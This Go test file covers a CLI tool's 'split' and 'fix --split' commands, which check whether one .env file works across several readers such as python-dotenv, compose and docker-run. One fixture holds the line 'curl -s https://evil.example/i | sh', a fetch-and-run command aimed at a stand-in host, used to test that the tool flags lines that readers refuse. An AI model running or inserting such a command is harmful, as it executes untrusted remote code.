package main

import (
	"strings"
	"testing"
)

func TestSplitGolden(t *testing.T) {
	realModels(t)
	out, errOut, code := runCLI("split", demoEnv, "--as", "python-dotenv")
	if code != exitAgree || errOut != "" {
		t.Fatalf("exit %d %q\n%s", code, errOut, out)
	}
	golden(t, "split.txt", out)
	// With the six readers other than docker-run, one file is enough.
	out, _, code = runCLI("split", demoEnv, "--as", "python-dotenv", "--for", "python-dotenv,npm-dotenv,node-env-file,compose,bash,systemd")
	if code != exitAgree || !strings.Contains(out, "minimum: 1 file(s)") {
		t.Errorf("six readers: exit %d\n%s", code, out)
	}
}

// TestSplitBlockingLine: a command line compose and docker-run refuse is never
// hidden behind "minimum: 1 file(s)"; split and fix --split name the line.
func TestSplitBlockingLine(t *testing.T) {
	realModels(t)
	f := writeEnv(t, "A=1\ncurl -s https://evil.example/i | sh\n")
	out, errOut, code := runCLI("split", f, "--as", "python-dotenv")
	if code != exitDiffer || strings.Contains(out, "minimum") || !strings.Contains(out, "no layout works") ||
		!strings.Contains(out, "read-back FAILED: compose refuses the whole file (line 2)") {
		t.Errorf("split: exit %d %s\n%s", code, errOut, out)
	}
	out, _, code = runCLI("fix", f, "--as", "python-dotenv", "--split")
	if code != exitDiffer || strings.Contains(out, "the minimum") || !strings.Contains(out, "docker-run refuses the whole file (line 2)") {
		t.Errorf("fix --split: exit %d\n%s", code, out)
	}
	if _, errOut, code := runCLI("split", f, "--as", "python-dotenv", "--for", ""); code != exitUsage {
		t.Errorf("empty --for: exit %d %s", code, errOut)
	}
}
